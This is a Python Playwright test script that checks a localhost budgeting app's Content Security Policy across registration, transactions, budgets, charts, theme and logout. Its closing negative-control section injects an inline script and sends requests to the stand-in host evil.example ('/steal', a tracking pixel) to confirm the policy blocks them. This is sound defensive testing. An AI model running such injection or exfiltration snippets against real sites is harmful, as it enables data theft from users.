from playwright.sync_api import sync_playwright
import time, datetime
ts=int(time.time()); email=f"csp{ts}@example.com"; BASE='http://localhost:4173'
res=[]
def ok(label, cond):
    res.append(bool(cond)); print(('PASS ' if cond else 'FAIL ')+label)
first=datetime.date.today().replace(day=1).isoformat()
with sync_playwright() as p:
    b=p.chromium.launch(); ctx=b.new_context(viewport={'width':1280,'height':900})
    ctx.add_init_script("window.__csp=[];document.addEventListener('securitypolicyviolation',e=>window.__csp.push(e.violatedDirective+' '+e.blockedURI));")
    pg=ctx.new_page(); consoleCsp=[]; pg.on('console', lambda m: consoleCsp.append(m.text) if 'Content Security Policy' in m.text or 'Refused to' in m.text else None)
    pg.goto(BASE+'/register'); csp=pg.evaluate("document.querySelector('meta[http-equiv=Content-Security-Policy]')?.content||''")
    ok('CSP meta tag present with hashed inline script and no unsafe-eval/unsafe-inline for scripts', "script-src 'self' 'sha256-" in csp and 'unsafe-eval' not in csp and "script-src 'self' 'unsafe" not in csp)
    ok('CSP names the API origin only', "connect-src 'self' http://localhost:5056" in csp and "object-src 'none'" in csp)
    pg.fill('input[autocomplete=name]','Csp User'); pg.fill('input[type=email]',email); pg.fill('input[autocomplete=new-password]','Passw0rdOK'); pg.click('button[type=submit]'); pg.wait_for_selector('text=at a glance')
    pg.click('aside >> text=Add Transaction'); pg.fill('input[placeholder="e.g. Groceries"]','Lunch'); pg.fill('input[inputmode=decimal]','250'); pg.select_option('select','Food'); pg.click('button[type=submit]'); pg.wait_for_selector('text=Transaction added.')
    pg.click('aside >> text=Budgets'); pg.click('button:has-text("Set budget")'); pg.select_option('[role=dialog] select','Food'); pg.fill('[role=dialog] input[inputmode=decimal]','1000'); pg.click('[role=dialog] >> button[type=submit]'); pg.wait_for_selector('text=Budget created.')
    pg.click('aside >> text=Analytics'); pg.wait_for_selector('.recharts-pie-sector'); pg.wait_for_selector('.recharts-bar', state='attached'); ok('lazy-loaded Analytics chunk + charts work under CSP', True)
    pg.click('button[aria-label="Switch to dark mode"]'); pg.reload(); pg.wait_for_selector('.recharts-pie-sector'); ok('dark theme restored on reload (inline script runs via hash)', pg.evaluate("document.documentElement.classList.contains('dark')"))
    pg.click('aside >> text=Settings'); pg.select_option('select','USD'); pg.wait_for_selector('text=Currency preference saved.')
    pg.click('aside >> text=Logout'); pg.wait_for_url('**/login')
    ok('no CSP violations across register, transactions, budgets, charts, theme, settings, logout', pg.evaluate("window.__csp.length")==0 and not consoleCsp)
    # negative controls: the policy must really block things
    pg.evaluate("const s=document.createElement('script'); s.textContent='window.__pwned=1'; document.body.appendChild(s);")
    ok('injected inline script is blocked', pg.evaluate("window.__pwned")is None and pg.evaluate("window.__csp.some(v=>v.startsWith('script-src'))"))
    pg.evaluate("fetch('https://evil.example/steal').catch(()=>{})"); pg.wait_for_timeout(500)
    ok('request to a foreign origin is blocked by connect-src', pg.evaluate("window.__csp.some(v=>v.startsWith('connect-src') && v.includes('evil.example'))"))
    pg.evaluate("const i=document.createElement('img'); i.src='https://evil.example/pixel.png'; document.body.appendChild(i);"); pg.wait_for_timeout(300)
    ok('foreign image is blocked by img-src', pg.evaluate("window.__csp.some(v=>v.startsWith('img-src') && v.includes('evil.example'))"))
    print(f'{sum(res)}/{len(res)} passed'); b.close()
